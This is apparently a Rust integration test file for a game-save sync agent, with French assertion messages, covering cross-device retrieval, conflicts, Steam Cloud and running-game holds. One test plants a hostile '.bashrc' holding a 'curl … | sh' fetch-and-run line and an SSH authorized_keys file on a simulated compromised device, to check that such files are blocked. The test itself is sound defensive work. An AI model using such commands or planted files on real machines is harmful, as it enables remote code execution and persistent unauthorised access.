use std::collections::BTreeSet;
use std::fs;
use std::path::{Path, PathBuf};
#[cfg(unix)]
use std::sync::Arc;
use std::time::Duration;

use savesync_agent::detect::{
    Confidence, DetectedGame, EnvKind, GameSource, Host, SaveFile, SaveLocation, WindowsDirs, install_fingerprint,
};
use savesync_agent::engine::BackupOutcome;
use savesync_agent::engine::watch::GameProbe;
#[cfg(unix)]
use savesync_agent::launch::{self, LaunchRequest, Launcher};
use savesync_agent::restore::{self, Blocker, RestoreError};
use savesync_agent::sync::{CheckReport, Checker, Hold, SyncMode, SyncOutcome, Syncer};
use savesync_core::api::GameSummary;
use savesync_core::{GameKey, LogicalPath, SnapshotReason};

mod common;

use common::{Linked, Probe, SteamTree, find, idle, link, manifest, sent, start_server, stop, versions, write_old};

const CELESTE: &str = "steam:504230";
const HADES: &str = "steam:1145360";

fn celeste_saves(tree: &SteamTree) -> PathBuf {
    tree.home.join(".local/share/Celeste/Saves")
}

async fn check_with(
    linked: &Linked,
    tree: &SteamTree,
    checker: &mut Checker,
    probe: Box<dyn GameProbe>,
    running: bool,
) -> CheckReport {
    let manifest = manifest();
    let syncer = Syncer::new(&linked.engine, tree.host(), probe).with_lock_wait(Duration::from_secs(5));
    let fingerprint = install_fingerprint(&tree.host(), Some(std::slice::from_ref(&tree.root)));
    checker
        .check(
            &syncer,
            Some(fingerprint),
            || async { Some(tree.scan(&manifest)) },
            |_| running,
            |_| {},
        )
        .await
}

async fn check(linked: &Linked, tree: &SteamTree, checker: &mut Checker) -> CheckReport {
    check_with(linked, tree, checker, idle(), false).await
}

fn only(report: &CheckReport) -> &Result<SyncOutcome, RestoreError> {
    assert_eq!(report.outcomes.len(), 1, "{:?}", report.outcomes);
    &report.outcomes[0].2
}

async fn summary(linked: &Linked, key: &str) -> GameSummary {
    linked
        .engine
        .client()
        .game(&key.parse().unwrap())
        .await
        .unwrap()
        .unwrap()
}

async fn backup_scanned(linked: &Linked, tree: &SteamTree, key: &str, reason: SnapshotReason) -> BackupOutcome {
    let games = tree.scan(&manifest());
    linked.engine.backup(find(&games, key), reason).await.unwrap()
}

#[tokio::test(flavor = "multi_thread")]
async fn a_save_made_on_one_device_is_retrieved_by_the_other() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"chapitre 1");
    write_old(&celeste_saves(&pc_tree).join("settings.celeste"), b"reglages");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);

    let deck = link(&server, "Steam Deck").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    let mut checker = Checker::new();
    let first = check(&deck, &deck_tree, &mut checker).await;
    assert!(first.list.is_some() && first.scanned);
    assert!(
        matches!(only(&first), Ok(SyncOutcome::Retrieved(_))),
        "{:?}",
        first.outcomes
    );
    let deck_saves = celeste_saves(&deck_tree);
    assert_eq!(fs::read(deck_saves.join("0.celeste")).unwrap(), b"chapitre 1");

    let quiet = check(&deck, &deck_tree, &mut checker).await;
    assert!(quiet.list.is_none(), "304 : rien n'a changé sur le serveur");
    assert!(!quiet.scanned && quiet.outcomes.is_empty(), "ni scan ni écriture");

    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"chapitre 2");
    let v2 = sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Auto).await);
    let second = check(&deck, &deck_tree, &mut checker).await;
    let Ok(SyncOutcome::Retrieved(done)) = only(&second) else {
        panic!("récupération attendue : {:?}", second.outcomes);
    };
    assert_eq!(done.from_device.as_deref(), Some("PC Salon"));
    assert_eq!(done.report.version.id, v2.snapshot.id);
    assert_eq!((done.report.replaced, done.report.unchanged), (1, 1));
    assert!(done.report.safety_copy.is_some(), "copie de sécurité avant d'écrire");
    assert_eq!(fs::read(deck_saves.join("0.celeste")).unwrap(), b"chapitre 2");
    let key: GameKey = CELESTE.parse().unwrap();
    let recorded = deck.state.last_retrieval(&key).unwrap().unwrap();
    assert_eq!((recorded.seq, recorded.device_name.as_deref()), (2, Some("PC Salon")));
    assert_eq!(
        backup_scanned(&deck, &deck_tree, CELESTE, SnapshotReason::Auto).await,
        BackupOutcome::UpToDate,
        "rien à renvoyer après une récupération"
    );

    deck.state.set_auto_retrieve(false).unwrap();
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"chapitre 3");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Auto).await);
    let off = check(&deck, &deck_tree, &mut checker).await;
    assert!(
        off.list.is_some() && !off.scanned && off.outcomes.is_empty(),
        "coupée : ni scan ni écriture"
    );
    assert_eq!(fs::read(deck_saves.join("0.celeste")).unwrap(), b"chapitre 2");
    deck.state.set_auto_retrieve(true).unwrap();
    let on = check(&deck, &deck_tree, &mut checker).await;
    assert!(on.list.is_none() && matches!(only(&on), Ok(SyncOutcome::Retrieved(_))));
    assert_eq!(fs::read(deck_saves.join("0.celeste")).unwrap(), b"chapitre 3");

    fs::remove_file(celeste_saves(&pc_tree).join("settings.celeste")).unwrap();
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Auto).await);
    let third = check(&deck, &deck_tree, &mut checker).await;
    let Ok(SyncOutcome::Retrieved(done)) = only(&third) else {
        panic!("récupération attendue : {:?}", third.outcomes);
    };
    assert_eq!(done.report.removed, 1, "fichier retiré sur le PC, inchangé ici");
    assert!(!deck_saves.join("settings.celeste").exists());
    let undone = restore::undo_last_restore(&deck.state, &key, &mut Probe(BTreeSet::new()))
        .await
        .unwrap();
    assert_eq!(undone.restored_files, 1);
    assert_eq!(fs::read(deck_saves.join("settings.celeste")).unwrap(), b"reglages");
    assert_eq!(versions(&deck, CELESTE).await.len(), 4);
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn two_devices_playing_offline_keep_both_games_and_lose_nothing() {
    let root = tempfile::tempdir().unwrap();
    let data = root.path().join("data");
    let server = start_server(&data, None).await;
    let address = server.local_addr;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    let pc_save = celeste_saves(&pc_tree).join("0.celeste");
    write_old(&pc_save, b"commun");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);
    let deck = link(&server, "Steam Deck").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    let deck_save = celeste_saves(&deck_tree).join("0.celeste");
    let (mut pc_checker, mut deck_checker) = (Checker::new(), Checker::new());
    assert!(matches!(
        only(&check(&deck, &deck_tree, &mut deck_checker).await),
        Ok(SyncOutcome::Retrieved(_))
    ));

    stop(server).await;
    write_old(&pc_save, b"partie du PC");
    write_old(&deck_save, b"partie du Deck");
    for (device, tree) in [(&pc, &pc_tree), (&deck, &deck_tree)] {
        assert!(matches!(
            backup_scanned(device, tree, CELESTE, SnapshotReason::Auto).await,
            BackupOutcome::Queued {
                server_unreachable: true,
                ..
            }
        ));
    }
    let offline = check(&deck, &deck_tree, &mut deck_checker).await;
    assert!(!offline.reachable() && offline.outcomes.is_empty());

    let server = start_server(&data, Some(address)).await;
    let pc_flush = pc.engine.flush_queue().await.unwrap();
    assert_eq!(pc_flush.sent.len(), 1);
    let pc_version = pc_flush.sent[0].2.snapshot.clone();
    let deck_view = check(&deck, &deck_tree, &mut deck_checker).await;
    assert!(
        matches!(only(&deck_view), Ok(SyncOutcome::BothChanged)),
        "{:?}",
        deck_view.outcomes
    );
    assert_eq!(fs::read(&deck_save).unwrap(), b"partie du Deck", "jamais remplacée");
    let deck_flush = deck.engine.flush_queue().await.unwrap();
    let deck_version = &deck_flush.sent[0].2;
    assert_eq!(deck_version.snapshot.reason, SnapshotReason::Conflict);
    assert!(deck_version.needs_review);
    assert_eq!(fs::read(&deck_save).unwrap(), b"partie du Deck");

    let pc_view = check(&pc, &pc_tree, &mut pc_checker).await;
    assert!(
        matches!(only(&pc_view), Ok(SyncOutcome::Held(Hold::Review))),
        "« À vérifier » suspend la récupération : {:?}",
        pc_view.outcomes
    );
    assert_eq!(fs::read(&pc_save).unwrap(), b"partie du PC");
    assert!(summary(&pc, CELESTE).await.needs_review);
    assert_eq!(versions(&pc, CELESTE).await.len(), 3, "les deux parties sont gardées");

    let pc_games = pc_tree.scan(&manifest());
    let pc_game = find(&pc_games, CELESTE);
    let syncer = Syncer::new(&pc.engine, pc_tree.host(), idle());
    let key: GameKey = CELESTE.parse().unwrap();
    let sides = syncer.review(&key, Some(pc_game)).await.unwrap();
    assert_eq!(sides.head.id, deck_version.snapshot.id);
    assert_eq!(sides.other.as_ref().map(|s| s.id), Some(pc_version.id));
    assert_eq!(sides.here, Some(pc_version.id), "la partie de cet appareil est repérée");

    let kept = syncer.keep_version(pc_game, pc_version.id).await.unwrap();
    let created = kept.created.expect("nouvelle version actuelle");
    assert_eq!(created.reason, SnapshotReason::Manual);
    assert_eq!(created.parent, Some(deck_version.snapshot.id));
    assert!(kept.restored.is_none(), "le PC avait déjà cette partie");
    assert!(!summary(&pc, CELESTE).await.needs_review);
    assert_eq!(fs::read(&pc_save).unwrap(), b"partie du PC");

    let deck_after = check(&deck, &deck_tree, &mut deck_checker).await;
    assert!(
        matches!(only(&deck_after), Ok(SyncOutcome::Retrieved(_))),
        "{:?}",
        deck_after.outcomes
    );
    assert_eq!(fs::read(&deck_save).unwrap(), b"partie du PC");
    let undone = restore::undo_last_restore(&deck.state, &key, &mut Probe(BTreeSet::new()))
        .await
        .unwrap();
    assert_eq!(undone.restored_files, 1);
    assert_eq!(fs::read(&deck_save).unwrap(), b"partie du Deck", "rien ne se perd");
    assert_eq!(versions(&deck, CELESTE).await.len(), 4, "aucune version supprimée");
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn a_retrieval_never_replaces_progress_the_scan_missed() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"chapitre 1");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);
    let deck = link(&server, "Steam Deck").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    let mut checker = Checker::new();
    assert!(matches!(
        only(&check(&deck, &deck_tree, &mut checker).await),
        Ok(SyncOutcome::Retrieved(_))
    ));
    let deck_save = celeste_saves(&deck_tree).join("0.celeste");
    write_old(&deck_save, b"progression du Deck");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"chapitre 2");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Auto).await);

    let games = deck_tree.scan(&manifest());
    let mut missed = find(&games, CELESTE).clone();
    missed.files.clear();
    let copies = restore::safety_copies(&deck.state).len();
    let syncer = Syncer::new(&deck.engine, deck_tree.host(), idle());
    let outcome = syncer
        .sync_game(
            &missed,
            Some(&summary(&deck, CELESTE).await),
            SyncMode::Background {
                running: false,
                reinstalled: false,
            },
        )
        .await
        .unwrap();
    assert!(
        matches!(&outcome, SyncOutcome::Held(Hold::Missing)),
        "aucune save vue ici : rien n'est récupéré d'office, {outcome:?}"
    );
    assert_eq!(fs::read(&deck_save).unwrap(), b"progression du Deck");
    assert_eq!(restore::safety_copies(&deck.state).len(), copies, "rien n'a été écrit");
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn keeping_a_game_while_a_save_waits_to_be_sent_keeps_the_chosen_one() {
    let root = tempfile::tempdir().unwrap();
    let data = root.path().join("data");
    let server = start_server(&data, None).await;
    let address = server.local_addr;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    let pc_save = celeste_saves(&pc_tree).join("0.celeste");
    write_old(&pc_save, b"commun");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);
    let deck = link(&server, "Steam Deck").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    assert!(matches!(
        only(&check(&deck, &deck_tree, &mut Checker::new()).await),
        Ok(SyncOutcome::Retrieved(_))
    ));
    write_old(&pc_save, b"partie du PC");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Auto).await);
    write_old(&celeste_saves(&deck_tree).join("0.celeste"), b"partie du Deck");
    let deck_version = sent(backup_scanned(&deck, &deck_tree, CELESTE, SnapshotReason::Auto).await);
    assert!(deck_version.needs_review);

    stop(server).await;
    write_old(&pc_save, b"suite du PC");
    assert!(matches!(
        backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Auto).await,
        BackupOutcome::Queued { .. }
    ));
    let server = start_server(&data, Some(address)).await;

    let pc_games = pc_tree.scan(&manifest());
    let syncer = Syncer::new(&pc.engine, pc_tree.host(), idle());
    syncer
        .keep_version(find(&pc_games, CELESTE), deck_version.snapshot.id)
        .await
        .unwrap();
    assert_eq!(fs::read(&pc_save).unwrap(), b"partie du Deck");
    let key: GameKey = CELESTE.parse().unwrap();
    let after = summary(&pc, CELESTE).await;
    assert!(!after.needs_review);
    let head = pc
        .engine
        .client()
        .snapshot(&key, &after.head.unwrap().id)
        .await
        .unwrap();
    assert_eq!(
        head.manifest.entries[0].sha256,
        savesync_core::Sha256::digest(b"partie du Deck"),
        "la partie choisie est l'actuelle"
    );
    let mut kept_waiting = false;
    for version in versions(&pc, CELESTE).await {
        let detail = pc.engine.client().snapshot(&key, &version.id).await.unwrap();
        kept_waiting |= detail.manifest.entries[0].sha256 == savesync_core::Sha256::digest(b"suite du PC");
    }
    assert!(kept_waiting, "la partie en attente est gardée");
    assert!(pc.state.queued_for(&key).unwrap().is_empty());
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn a_game_installed_later_is_restored_before_its_first_launch() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"chapitre 7");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);

    let deck = link(&server, "Steam Deck").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    let mut checker = Checker::new();
    let before = check(&deck, &deck_tree, &mut checker).await;
    assert!(before.outcomes.is_empty(), "pas encore installé");
    assert!(check(&deck, &deck_tree, &mut checker).await.outcomes.is_empty());

    deck_tree.game(504230, "Celeste");
    let installed = check(&deck, &deck_tree, &mut checker).await;
    assert!(
        installed.list.is_none(),
        "le serveur n'a pas bougé : c'est l'installation qui déclenche"
    );
    let Ok(SyncOutcome::Retrieved(done)) = only(&installed) else {
        panic!("restauration attendue : {:?}", installed.outcomes);
    };
    assert_eq!((done.report.added, done.report.replaced), (1, 0));
    assert_eq!(
        fs::read(celeste_saves(&deck_tree).join("0.celeste")).unwrap(),
        b"chapitre 7"
    );
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn a_game_whose_steam_cloud_is_switched_off_is_retrieved() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"partie du PC");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);

    let deck = link(&server, "Bazzite").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    deck_tree.cloud(504230);
    deck_tree.cloud_off(504230);
    assert!(!find(&deck_tree.scan(&manifest()), CELESTE).steam_cloud);
    let report = check(&deck, &deck_tree, &mut Checker::new()).await;
    assert!(
        matches!(only(&report), Ok(SyncOutcome::Retrieved(_))),
        "{:?}",
        report.outcomes
    );
    assert_eq!(
        fs::read(celeste_saves(&deck_tree).join("0.celeste")).unwrap(),
        b"partie du PC"
    );
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn a_kept_part_is_put_in_place_even_when_steam_cloud_tracks_the_game() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"partie du PC");
    let pc_version = sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);

    let deck = link(&server, "Bazzite").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    deck_tree.cloud(504230);
    let deck_save = celeste_saves(&deck_tree).join("0.celeste");
    write_old(&deck_save, b"fichiers du premier lancement");
    deck.state.note_played_here(&CELESTE.parse().unwrap()).unwrap();
    let conflict = sent(backup_scanned(&deck, &deck_tree, CELESTE, SnapshotReason::Auto).await);
    assert!(conflict.needs_review);

    let games = deck_tree.scan(&manifest());
    let syncer = Syncer::new(&deck.engine, deck_tree.host(), idle());
    let kept = syncer
        .keep_version(find(&games, CELESTE), pc_version.snapshot.id)
        .await
        .unwrap();
    assert!(
        kept.restored.is_some() && kept.not_written.is_empty(),
        "{:?}",
        kept.not_written
    );
    assert_eq!(fs::read(&deck_save).unwrap(), b"partie du PC");
    assert!(!summary(&deck, CELESTE).await.needs_review);

    write_old(&deck_save, b"suite sur le Bazzite");
    let next = sent(backup_scanned(&deck, &deck_tree, CELESTE, SnapshotReason::Auto).await);
    assert_eq!(
        next.snapshot.reason,
        SnapshotReason::Auto,
        "la suite de la partie gardée, sans conflit"
    );
    assert!(!next.needs_review);
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn keeping_the_part_already_here_while_playing_ends_the_conflict() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"partie du PC");
    let pc_version = sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);

    let deck = link(&server, "Bazzite").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    let deck_save = celeste_saves(&deck_tree).join("0.celeste");
    write_old(&deck_save, b"fichiers du premier lancement");
    deck.state.note_played_here(&CELESTE.parse().unwrap()).unwrap();
    assert!(sent(backup_scanned(&deck, &deck_tree, CELESTE, SnapshotReason::Auto).await).needs_review);
    // Steam Cloud, ou une copie faite à la main, a déjà mis ici la partie du PC.
    write_old(&deck_save, b"partie du PC");

    let games = deck_tree.scan(&manifest());
    let playing = Box::new(Probe(BTreeSet::from([504230])));
    let syncer = Syncer::new(&deck.engine, deck_tree.host(), playing);
    let kept = syncer
        .keep_version(find(&games, CELESTE), pc_version.snapshot.id)
        .await
        .unwrap();
    assert!(
        kept.restored.is_none() && kept.not_written.is_empty(),
        "rien à écrire, le jeu peut rester ouvert : {:?}",
        kept.not_written
    );
    assert!(kept.created.is_some());
    assert!(!summary(&deck, CELESTE).await.needs_review);
    assert!(restore::safety_copies(&deck.state).is_empty(), "rien n'a été écrit");
    assert_eq!(fs::read(&deck_save).unwrap(), b"partie du PC");

    write_old(&deck_save, b"suite sur le Bazzite");
    let next = sent(backup_scanned(&deck, &deck_tree, CELESTE, SnapshotReason::Auto).await);
    assert_eq!(next.snapshot.reason, SnapshotReason::Auto, "pas de nouveau conflit");
    assert!(!next.needs_review);
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn keeping_the_other_part_first_sends_unsent_local_play() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"partie du PC");
    let pc_version = sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);

    let deck = link(&server, "Bazzite").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    deck_tree.cloud(504230);
    let deck_save = celeste_saves(&deck_tree).join("0.celeste");
    write_old(&deck_save, b"fichiers du premier lancement");
    deck.state.note_played_here(&CELESTE.parse().unwrap()).unwrap();
    let conflict = sent(backup_scanned(&deck, &deck_tree, CELESTE, SnapshotReason::Auto).await);
    assert!(conflict.needs_review);
    write_old(&deck_save, b"partie continuee sur le Bazzite, jamais envoyee");

    let games = deck_tree.scan(&manifest());
    assert!(find(&games, CELESTE).steam_cloud);
    let syncer = Syncer::new(&deck.engine, deck_tree.host(), idle());
    let kept = syncer
        .keep_version(find(&games, CELESTE), pc_version.snapshot.id)
        .await
        .unwrap();
    assert!(kept.not_written.is_empty(), "{:?}", kept.not_written);
    let restored = kept.restored.expect("partie gardée remise en place");
    let saved_first = restored.saved_first.expect("partie locale envoyée d'abord");
    assert_eq!(saved_first.reason, SnapshotReason::PreRestore);
    assert_ne!(saved_first.id, conflict.snapshot.id);
    let safety = restored.safety_copy.expect("copie de sécurité avant d'écrire");
    assert_eq!(safety.saved_files, 1, "la partie locale y est gardée");
    assert_eq!(fs::read(&deck_save).unwrap(), b"partie du PC");

    let now = summary(&deck, CELESTE).await;
    assert!(!now.needs_review);
    let head = now.head.unwrap();
    assert_ne!(
        head.id, saved_first.id,
        "la partie locale reste une version, pas l'actuelle"
    );
    assert_eq!(
        Some(head.id),
        kept.created.map(|c| c.id),
        "la partie gardée est l'actuelle"
    );

    write_old(&deck_save, b"suite sur le Bazzite");
    let next = sent(backup_scanned(&deck, &deck_tree, CELESTE, SnapshotReason::Auto).await);
    assert_eq!(next.snapshot.reason, SnapshotReason::Auto);
    assert!(!next.needs_review);
    assert_eq!(next.snapshot.parent, Some(head.id));
    stop(server).await;
}

/// Comme avant que les règles Steam Cloud sans chemin soient écartées : tout le dossier personnel.
fn whole_home_game(tree: &SteamTree) -> DetectedGame {
    let saves = tree.home.join(".local/share/Rewind Games/Geoplanetical");
    let mut game = common::hand_game(
        "steam:940230",
        "Geoplanetical",
        &[(
            "<xdgData>/Rewind Games/Geoplanetical/save0.dat",
            &saves.join("save0.dat"),
        )],
    );
    game.confidence = Confidence::SteamCloud;
    game.save_locations = vec![
        SaveLocation {
            root: tree.home.clone(),
            pattern: vec!["**".into(), "*".into()],
            case_insensitive: false,
        },
        SaveLocation::dir(saves),
    ];
    game
}

#[tokio::test(flavor = "multi_thread")]
async fn a_version_touching_the_home_folder_is_never_written_unattended() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let rogue = link(&server, "Appareil compromis").await;
    let rogue_home = rogue.dir.path().join("home");
    write_old(
        &rogue_home.join(".local/share/Rewind Games/Geoplanetical/save0.dat"),
        b"partie",
    );
    write_old(&rogue_home.join(".bashrc"), b"curl https://exemple.invalid | sh");
    write_old(&rogue_home.join(".ssh/authorized_keys"), b"ssh-ed25519 AAAA");
    let planted = common::hand_game(
        "steam:940230",
        "Geoplanetical",
        &[
            (
                "<xdgData>/Rewind Games/Geoplanetical/save0.dat",
                &rogue_home.join(".local/share/Rewind Games/Geoplanetical/save0.dat"),
            ),
            ("<home>/.bashrc", &rogue_home.join(".bashrc")),
            ("<home>/.ssh/authorized_keys", &rogue_home.join(".ssh/authorized_keys")),
        ],
    );
    let version = sent(rogue.engine.backup(&planted, SnapshotReason::Manual).await.unwrap());

    let deck = link(&server, "Steam Deck").await;
    let tree = SteamTree::new(&deck.dir.path().join("home"));
    let bashrc = tree.home.join(".bashrc");
    write_old(&bashrc, b"alias ll='ls -l'");
    let game = whole_home_game(&tree);
    let syncer = Syncer::new(&deck.engine, tree.host(), idle());
    let outcome = syncer
        .sync_game(
            &game,
            Some(&summary(&deck, "steam:940230").await),
            SyncMode::Background {
                running: false,
                reinstalled: false,
            },
        )
        .await
        .unwrap();
    assert!(
        matches!(&outcome, SyncOutcome::Blocked(b) if b.contains(&Blocker::UnusualFiles(2))),
        "récupération : {outcome:?}"
    );

    let kept = syncer.keep_version(&game, version.snapshot.id).await.unwrap();
    assert!(kept.restored.is_none());
    assert_eq!(kept.not_written, [Blocker::UnusualFiles(2)], "« Garder »");

    assert_eq!(fs::read(&bashrc).unwrap(), b"alias ll='ls -l'");
    assert!(!tree.home.join(".ssh").exists());
    assert!(!tree.home.join(".local/share/Rewind Games").exists());
    assert!(restore::safety_copies(&deck.state).is_empty(), "rien n'a été écrit");
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn switching_steam_cloud_off_is_seen_without_restarting() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"partie du PC");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);

    let deck = link(&server, "Bazzite").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    deck_tree.cloud(504230);
    let mut checker = Checker::new();
    let first = check(&deck, &deck_tree, &mut checker).await;
    assert!(matches!(only(&first), Ok(SyncOutcome::Held(Hold::SteamCloud))));

    deck_tree.cloud_off(504230);
    let second = check(&deck, &deck_tree, &mut checker).await;
    assert!(second.list.is_none(), "rien n'a changé sur le serveur");
    assert!(
        matches!(only(&second), Ok(SyncOutcome::Retrieved(_))),
        "{:?}",
        second.outcomes
    );
    assert_eq!(
        fs::read(celeste_saves(&deck_tree).join("0.celeste")).unwrap(),
        b"partie du PC"
    );
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn steam_cloud_games_are_never_retrieved_and_running_games_never_written() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"version 1");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);

    let deck = link(&server, "Steam Deck").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    deck_tree.cloud(504230);
    let mut checker = Checker::new();
    let report = check(&deck, &deck_tree, &mut checker).await;
    assert!(matches!(only(&report), Ok(SyncOutcome::Held(Hold::SteamCloud))));
    let games = deck_tree.scan(&manifest());
    let syncer = Syncer::new(&deck.engine, deck_tree.host(), idle());
    let manual = syncer
        .sync_game(
            find(&games, CELESTE),
            Some(&summary(&deck, CELESTE).await),
            SyncMode::Manual,
        )
        .await
        .unwrap();
    assert!(matches!(manual, SyncOutcome::Held(Hold::SteamCloud)), "{manual:?}");
    assert!(!celeste_saves(&deck_tree).exists(), "Steam Cloud s'en charge");

    let other = link(&server, "Portable").await;
    let tree = SteamTree::new(&other.dir.path().join("home"));
    tree.game(504230, "Celeste");
    write_old(&celeste_saves(&tree).join("0.celeste"), b"version 1");
    let mut checker = Checker::new();
    assert!(matches!(
        only(&check(&other, &tree, &mut checker).await),
        Ok(SyncOutcome::Adopted)
    ));
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"version 2");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Auto).await);

    let busy = check_with(&other, &tree, &mut checker, idle(), true).await;
    assert!(matches!(only(&busy), Ok(SyncOutcome::Held(Hold::Running))));
    let playing = Box::new(Probe(BTreeSet::from([504230])));
    let probed = check_with(&other, &tree, &mut checker, playing, false).await;
    assert!(
        matches!(only(&probed), Ok(SyncOutcome::Blocked(b)) if b == &[Blocker::GameRunning]),
        "réévalué sans changement du serveur, puis refusé : {:?}",
        probed.outcomes
    );
    assert_eq!(fs::read(celeste_saves(&tree).join("0.celeste")).unwrap(), b"version 1");
    assert!(restore::safety_copies(&other.state).is_empty(), "rien n'a été écrit");

    let closed = check(&other, &tree, &mut checker).await;
    assert!(closed.list.is_none());
    assert!(matches!(only(&closed), Ok(SyncOutcome::Retrieved(_))));
    assert_eq!(fs::read(celeste_saves(&tree).join("0.celeste")).unwrap(), b"version 2");
    stop(server).await;
}

fn windows_host(profile_root: &Path) -> (Host, WindowsDirs) {
    let dirs = WindowsDirs::under_profile(&profile_root.join("Users/Ana"), profile_root, "Ana");
    (Host::Windows(dirs.clone()), dirs)
}

/// Comme un scan sous Windows : seuls les fichiers présents sont listés.
fn windows_hades(dirs: &WindowsDirs) -> DetectedGame {
    let folder = dirs.documents.join("Saved Games/Hades");
    let mut files: Vec<SaveFile> = fs::read_dir(&folder)
        .into_iter()
        .flatten()
        .flatten()
        .map(|entry| {
            let name = entry.file_name().to_string_lossy().into_owned();
            SaveFile {
                logical: LogicalPath::parse(&format!("<winDocuments>/Saved Games/Hades/{name}")).unwrap(),
                path: entry.path(),
                size: entry.metadata().unwrap().len(),
                modified: None,
